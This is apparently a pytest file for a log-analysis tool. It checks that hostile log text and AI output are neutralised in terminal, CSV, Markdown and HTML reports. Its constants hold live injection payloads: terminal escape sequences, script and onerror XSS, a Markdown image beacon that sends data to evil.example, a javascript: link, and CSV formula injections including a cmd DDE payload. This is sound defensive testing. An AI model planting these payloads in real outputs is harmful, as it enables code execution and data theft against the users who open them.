"""Untrusted content must be neutralized in every place it is written out.

Log lines (and the AI output derived from them) are attacker-controlled,
and this tool writes them into a terminal, CSV files opened in
spreadsheets, Markdown viewed in renderers, and HTML opened in browsers.
These tests push hostile payloads through each sink and check the
*effective* result - e.g. Markdown is rendered with a real CommonMark
parser with raw HTML enabled (the dangerous configuration) rather than
string-matched.

Regressions guarded here (all found by auditing the original output
code): Rich markup in log text crashing the terminal report with
`MarkupError` and silently swallowing bracketed evidence such as
`[client 1.2.3.4]`; CSV formula injection (CWE-1236); Markdown raw-HTML,
image and link injection; terminal escape sequences in AI output.
"""

from __future__ import annotations

import csv
import io
import json
import re
from collections.abc import AsyncIterator

import pytest
from markdown_it import MarkdownIt
from rich.console import Console

from src.analysis.repair import repair_and_validate
from src.core.models import (
    AIAnalysisResult,
    AnalysisRecord,
    AnalysisReport,
    DetectionMatch,
    LogEntry,
    Severity,
)
from src.detection.context import build_context
from src.ollama.streaming import consume_stream
from src.reporting import csv_report, html_report, markdown, terminal
from src.utils.security import terminal_safe

# Rich markup that is dangerous (unbalanced closing tag -> MarkupError;
# [link=...] -> clickable hyperlink) and benign-but-lowercase brackets that
# Rich would silently swallow as a style tag.
MARKUP = "[link=http://evil.example]CLICKME[/link] [bold red]LOUD[/bold red] [/nonexistent]"
BENIGN_BRACKETS = "[client 203.0.113.5] [error]"
# CSI colour, OSC window-title, and OSC-8 hyperlink sequences.
ESCAPES = (
    "before\x1b[31mINJECTED\x1b[0m\x1b]0;PWNED-TITLE\x07"
    "\x1b]8;;http://evil.example\x07LINK\x1b]8;;\x07after"
)
RAW_HTML = "<script>alert(1)</script><img src=x onerror=alert(2)>"
MD_INJECTION = (
    "![pixel](http://evil.example/steal?d=secret) [click](javascript:alert(3)) "
    "<http://evil.example/auto>"
)
BACKTICK_BREAKOUT = "x` ![pixel](http://evil.example/b) `y"
# A pipe or newline in ANY table cell (including inside a code span, where
# GFM still splits cells) must not add columns or rows.
TABLE_BREAKER = "a | b\n| c | d |"
FORMULAS = [
    '=HYPERLINK("http://evil.example/?x","click")',
    "+cmd|' /C calc'!A0",
    "@SUM(1+1)",
    "-2+3",
    "\t=1+1",
    "\r=1+1",
]
FORMULA_TRIGGERS = ("=", "+", "-", "@", "\t", "\r")


def _entry(**overrides: object) -> LogEntry:
    fields: dict[str, object] = {
        "raw_line": "raw",
        "line_number": 1,
        "source_file": "/var/log/app.log",
        "message": "message",
    }
    fields.update(overrides)
    return LogEntry(**fields)


def _detection(entry: LogEntry, **overrides: object) -> DetectionMatch:
    fields: dict[str, object] = {
        "rule_id": "T-001",
        "rule_name": "rule",
        "category": "test",
        "severity": Severity.HIGH,
        "description": "description",
        "log_entry": entry,
    }
    fields.update(overrides)
    return DetectionMatch(**fields)


def _record(entry: LogEntry, **result_overrides: object) -> AnalysisRecord:
    result: dict[str, object] = {
        "severity": Severity.HIGH,
        "attack_type": "attack",
        "summary": "summary",
        "detailed_analysis": "detail",
        "attacker_behavior": "behavior",
        "confidence": 0.5,
        "requires_immediate_action": False,
    }
    result.update(result_overrides)
    return AnalysisRecord(
        result=AIAnalysisResult(**result),
        log_entry=entry,
        model_name="model",
        prompt_version="v1",
        schema_version="1.0.0",
        latency_ms=1.0,
    )


def _report(
    entries: list[LogEntry], detections: list[DetectionMatch], records: list[AnalysisRecord]
) -> AnalysisReport:
    return AnalysisReport(
        tool_version="0.1.0",
        model_used="model",
        files_analyzed=sorted({e.source_file for e in entries}),
        detections=detections,
        ai_analyses=records,
        cross_log_context=build_context(entries, detections),
    )


@pytest.fixture
def markup_report() -> AnalysisReport:
    """Rich markup / escape sequences / bracketed evidence in every
    untrusted terminal-facing field."""
    e1 = _entry(source_file="/var/log/a.log", host=MARKUP, source_ip=None, message=BENIGN_BRACKETS)
    e2 = _entry(source_file="/var/log/b.log", source_ip=BENIGN_BRACKETS, line_number=2)
    e3 = _entry(source_file="/var/log/c.log", source_ip=BENIGN_BRACKETS, line_number=3)
    detection = _detection(
        e1, rule_id="T-1", rule_name=MARKUP, category=BENIGN_BRACKETS, description=ESCAPES
    )
    record = _record(
        e1,
        attack_type=MARKUP,
        summary=ESCAPES,
        detailed_analysis=MARKUP,
        attacker_behavior=ESCAPES,
        recommendations=[MARKUP, ESCAPES],
    )
    return _report([e1, e2, e3], [detection], [record])


@pytest.fixture
def injection_report() -> AnalysisReport:
    """Raw HTML, Markdown links/images, backtick breakout, table-breaking
    characters, and CSV formulas across every field a writer emits."""
    e1 = _entry(
        raw_line=FORMULAS[1],
        user=FORMULAS[0],
        host=FORMULAS[2],
        source_ip=None,
        source_file="@evil.log",
        message=RAW_HTML,
    )
    e2 = _entry(
        raw_line=MD_INJECTION, user=BACKTICK_BREAKOUT, line_number=2, source_ip="203.0.113.5"
    )
    e3 = _entry(line_number=3, source_ip=BACKTICK_BREAKOUT)  # rendered inside a code span
    d1 = _detection(e1, rule_name=FORMULAS[0], description=FORMULAS[1], category=FORMULAS[2])
    d2 = _detection(
        e2,
        rule_id="T-2",
        rule_name=RAW_HTML,
        description=f"{MD_INJECTION} | extra | cells\n| new | row |",
        category=MD_INJECTION,
    )
    d3 = _detection(
        e3, rule_id="T-3", rule_name=TABLE_BREAKER, description="d", category=TABLE_BREAKER
    )
    e4 = _entry(line_number=4, source_ip=TABLE_BREAKER)  # pipe inside a code-spanned table cell
    d4 = _detection(e4, rule_id="T-4", rule_name="plain rule", description="d")
    r1 = _record(
        e1,
        attack_type=FORMULAS[0],
        summary=RAW_HTML,
        detailed_analysis=MD_INJECTION,
        attacker_behavior=BACKTICK_BREAKOUT,
        mitre_tactics=[RAW_HTML, "T1110"],
        recommendations=[MD_INJECTION, FORMULAS[1], RAW_HTML],
    )
    return _report([e1, e2, e3, e4], [d1, d2, d3, d4], [r1])


def _terminal_output(report: AnalysisReport, *, force_terminal: bool = True) -> str:
    buffer = io.StringIO()
    console = Console(
        file=buffer, force_terminal=force_terminal, color_system="standard", width=500
    )
    terminal.render_report(report, console)
    return buffer.getvalue()


class TestTerminalSafe:
    def test_escape_sequences_are_removed_and_text_kept(self) -> None:
        assert terminal_safe(ESCAPES) == "beforeINJECTEDLINKafter"

    def test_carriage_return_is_removed(self) -> None:
        # A bare CR overwrites the start of the line in a terminal, which
        # lets a log line hide what precedes it.
        assert terminal_safe("real evidence\rforged line") == "real evidenceforged line"

    def test_tabs_and_newlines_are_preserved(self) -> None:
        assert terminal_safe("a\tb\nc") == "a\tb\nc"

    @pytest.mark.parametrize("text", [MARKUP, BENIGN_BRACKETS, "[/]", "x [/nonexistent] y"])
    def test_markup_is_rendered_literally(self, text: str) -> None:
        buffer = io.StringIO()
        Console(file=buffer, force_terminal=False, width=500).print(terminal_safe(text))
        assert buffer.getvalue().strip() == text

    def test_benign_text_is_unchanged(self) -> None:
        text = "Failed password for root from 203.0.113.5 port 22"
        assert terminal_safe(text) == text


class TestTerminalReportHostileContent:
    def test_unbalanced_closing_tag_does_not_crash(self, markup_report: AnalysisReport) -> None:
        _terminal_output(markup_report)  # raised rich.errors.MarkupError before the fix

    def test_bracketed_evidence_is_shown_not_swallowed(self, markup_report: AnalysisReport) -> None:
        output = _terminal_output(markup_report, force_terminal=False)
        assert "[client 203.0.113.5]" in output
        assert "[/nonexistent]" in output

    def test_injected_hyperlinks_and_titles_do_not_reach_the_terminal(
        self, markup_report: AnalysisReport
    ) -> None:
        output = _terminal_output(markup_report)
        assert "\x1b]8;" not in output  # OSC-8 hyperlink
        assert "\x1b]0;" not in output  # window-title change
        assert "\x1b[31mINJECTED" not in output  # injected colour code
        assert "beforeINJECTEDLINKafter" in output  # the text itself survives


class TestCSVFormulaInjection:
    @staticmethod
    def _rows(report: AnalysisReport) -> list[dict[str, str]]:
        return list(csv.DictReader(io.StringIO(csv_report.render(report))))

    def test_no_cell_can_start_a_spreadsheet_formula(
        self, injection_report: AnalysisReport
    ) -> None:
        for row in self._rows(injection_report):
            for column, value in row.items():
                assert not value.startswith(FORMULA_TRIGGERS), (column, value)

    def test_dangerous_values_are_defanged_not_dropped(
        self, injection_report: AnalysisReport
    ) -> None:
        cells = {value for row in self._rows(injection_report) for value in row.values()}
        assert "'" + FORMULAS[0] in cells
        assert "'" + FORMULAS[1] in cells

    def test_ordinary_values_are_unchanged(self, injection_report: AnalysisReport) -> None:
        rows = self._rows(injection_report)
        assert any(row["src"] == "203.0.113.5" for row in rows)
        assert any(row["signature_id"] == "T-2" for row in rows)

    def test_numeric_columns_are_untouched(self, injection_report: AnalysisReport) -> None:
        for row in self._rows(injection_report):
            assert row["severity"].isdigit()


class TestMarkdownInjection:
    @staticmethod
    def _rendered(report: AnalysisReport) -> str:
        # Raw HTML enabled: the configuration an attacker hopes for.
        html: str = MarkdownIt("commonmark").enable("table").render(markdown.render(report))
        return html.lower()

    def test_no_script_or_image_elements_are_produced(
        self, injection_report: AnalysisReport
    ) -> None:
        rendered = self._rendered(injection_report)
        assert "<script" not in rendered
        assert "<img" not in rendered

    def test_no_attacker_links_are_produced(self, injection_report: AnalysisReport) -> None:
        rendered = self._rendered(injection_report)
        assert 'href="javascript' not in rendered
        assert "evil.example" not in "".join(re.findall(r'href="([^"]*)"', rendered))

    def test_backtick_cannot_break_out_of_a_code_span(
        self, injection_report: AnalysisReport
    ) -> None:
        rendered = self._rendered(injection_report)
        assert "<img" not in rendered
        # The whole payload must sit, verbatim and inert, inside ONE <code> element.
        assert f"<code>{BACKTICK_BREAKOUT}</code>" in rendered

    def test_table_structure_survives_pipes_and_newlines(
        self, injection_report: AnalysisReport
    ) -> None:
        # GFM silently drops excess cells and turns an injected newline into
        # an extra row, so "5 cells per row" cannot detect corruption. The
        # real checks: one body row per detection, and the pipe-laden text
        # arrives intact inside a single cell.
        rendered = self._rendered(injection_report)
        tables = re.findall(r"<table>.*?</table>", rendered, re.S)
        detections = next(t for t in tables if "<th>rule</th>" in t)
        rows = re.findall(r"<tr>.*?</tr>", detections, re.S)
        assert len(rows) - 1 == len(injection_report.detections)  # minus the header row
        cells = re.findall(r"<td>(.*?)</td>", detections, re.S)
        assert any("a | b | c | d |" in cell for cell in cells)  # category, one cell
        assert any("<code>a | b | c | d |</code>" in cell for cell in cells)  # code-spanned source

    def test_benign_text_stays_readable(self) -> None:
        entry = _entry(source_ip="203.0.113.5")
        report = _report(
            [entry],
            [
                _detection(
                    entry,
                    rule_name="SSH brute-force",
                    description="Five failed logins from 203.0.113.5",
                )
            ],
            [],
        )
        text = markdown.render(report)
        assert "SSH brute-force" in text
        assert "Five failed logins from 203.0.113.5" in text


class TestHTMLInjection:
    """HTML output was already safe; this guards against regressing it."""

    def test_payloads_are_escaped(self, injection_report: AnalysisReport) -> None:
        html = html_report.render(injection_report)
        assert "<script>alert(1)" not in html
        assert "<img src=x onerror" not in html
        assert "&lt;script&gt;" in html

    def test_only_the_reports_own_script_is_present(self, injection_report: AnalysisReport) -> None:
        assert html_report.render(injection_report).count("<script") == 1


class TestAIOutputSanitization:
    @staticmethod
    def _payload(**overrides: object) -> str:
        data: dict[str, object] = {
            "severity": "HIGH",
            "attack_type": "SSH Brute Force",
            "summary": "ok",
            "detailed_analysis": "ok",
            "attacker_behavior": "ok",
            "mitre_tactics": ["T1110"],
            "recommendations": ["Block the IP."],
            "confidence": 0.9,
            "requires_immediate_action": True,
        }
        data.update(overrides)
        return json.dumps(data)  # control characters become \u001b etc. in the JSON text

    def test_control_characters_are_stripped_from_every_string_field(self) -> None:
        result = repair_and_validate(
            self._payload(
                attack_type="a\x1b[31mb",
                summary="s\x1b]0;PWNED\x07t",
                detailed_analysis="d\x1bx",
                attacker_behavior="b\x07c",
                mitre_tactics=["T1110\x1b"],
                recommendations=["r\x1b[2Jx"],
            )
        )
        dumped = json.dumps(result.model_dump(mode="json"))
        assert "\\u001b" not in dumped
        assert "\\u0007" not in dumped
        assert result.attack_type == "ab"
        assert result.summary == "st"
        assert result.recommendations == ["rx"]

    def test_legitimate_whitespace_in_ai_text_is_preserved(self) -> None:
        result = repair_and_validate(
            self._payload(detailed_analysis="line one\nline two\tindented")
        )
        assert result.detailed_analysis == "line one\nline two\tindented"


class TestStreamingRender:
    @pytest.mark.asyncio
    async def test_live_render_strips_escape_sequences_from_model_output(self) -> None:
        async def chunks() -> AsyncIterator[str]:
            yield "safe "
            yield ESCAPES
            yield " [/nonexistent] [bold]x[/bold]"

        buffer = io.StringIO()
        console = Console(file=buffer, force_terminal=True, color_system=None, width=500)
        await consume_stream(chunks(), live_render=True, console=console)
        output = buffer.getvalue()
        assert "\x1b" not in output
        assert "beforeINJECTEDLINKafter" in output
        assert "[/nonexistent] [bold]x[/bold]" in output
